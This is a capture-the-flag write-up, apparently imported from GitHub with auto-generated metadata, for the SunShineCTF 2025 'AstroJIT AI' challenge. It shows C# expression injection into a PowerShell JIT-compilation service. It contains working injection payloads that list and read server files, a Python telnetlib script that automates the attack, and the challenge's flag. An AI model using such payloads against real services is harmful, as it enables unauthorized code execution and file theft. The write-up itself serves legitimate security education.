---
title: "AstroJIT AI CTF Writeup"
contest: "SunShineCTF-2025_Writeups"
year: "2025"
difficulty: "medium"
vuln_type: "web_rce"
attack_chain: "nc astrojit.sunshinectf.games 25006 → {System.String.Join(\",\",System.IO.Directory.GetFiles(\".\"))} → Connect in guest mode:"
key_payload: "|"
one_liner: "AstroJIT AI CTF Writeup"
lesson: "|"
quality: "medium"
full_path: "SunShineCTF-2025_Writeups-AstroJIT AI CTF Writeup.full.md"
meta_path: "SunShineCTF-2025_Writeups-AstroJIT AI CTF Writeup.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "AstroJIT AI CTF Writeup"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 5
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/muralikrish9/SunShineCTF-2025_Writeups/blob/main/AstroJIT AI/astrojit-writeup.md"
wp_author: "muralikrish9"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（SunShineCTF-2025_Writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: SunShineCTF-2025_Writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# AstroJIT AI CTF Writeup

# AstroJIT AI CTF Writeup

## Challenge Summary
AstroJIT AI is a remote PowerShell application that JIT-compiles user-provided "weight" lists into C#. The service exposes a menu with options to register weights, chat with the AI, train on emails, inspect weights, and exit. Guest access skips the API token requirement, letting us interact with every menu item.

## Recon
- Submitting a simple payload like `{1,2,3}` to option 1 succeeds and returns to the menu.
- Feeding `{nan}` breaks compilation. PowerShell prints the generated C# source from `/app/evil_corp_ai.ps1`, confirming our input is spliced into `new[]{ ... }` within `CalculatePrecompiledWeights()`.
- The leaked source reveals only semicolons are stripped; otherwise, the payload becomes a raw C# expression evaluated inside the trusted app domain.

## Vulnerability
Because the service compiles our brace-delimited values directly into a C# array literal, we can supply arbitrary expressions. No sandboxing prevents filesystem access from within the compiled code, and the later "Weight Debugging" option echoes the evaluated results without the censorship logic that filters the chat bot output.

## Exploitation Steps
1. Connect in guest mode:
   ```bash
   nc astrojit.sunshinectf.games 25006
   ```
2. Choose option 1 (Register Weights) and submit a discovery payload, for example:
   ```
   {System.String.Join(",",System.IO.Directory.GetFiles("."))}
   ```
   This lists local files, revealing `flag.txt`.
3. Re-run option 1 with a read payload:
   ```
   {System.IO.File.ReadAllText("flag.txt")}
   ```
4. Choose option 4 (Weight Debugging). The service prints the stored weight for `a`, which now contains the flag.

## Automation Snippet
```python
import telnetlib

HOST, PORT = 'astrojit.sunshinectf.games', 25006

with telnetlib.Telnet(HOST, PORT) as t:
    t.read_until(b'use guest mode: ')
    t.write(b'\n')
    t.read_until(b'Enter an option: ')
    t.write(b'1\n')
    t.read_until(b'Weights: ')
    t.write(b'{System.IO.File.ReadAllText("flag.txt")}\n')
    t.read_until(b'Enter an option: ')
    t.write(b'4\n')
    print(t.read_until(b'Enter an option: ').decode())
```

## Flag
```
sun{evil-corp-one-uprising-at-a-time-folks-may-be-evil-but-do-not-get-burnt-out-just-burn-the-building-down-before-you-go-we-need-the-insurance-money}
```

## Takeaways
- Treat any user-controlled strings that reach `Add-Type` in PowerShell as code; expression-level sanitisation is mandatory.
- Attempted censorship applied only to chat responses, leaving other functionality (like weight debugging) as a clean data exfiltration channel.
- Even without semicolons, C# expressions provide ample surface for file I/O and other privileged actions when executed in-process.
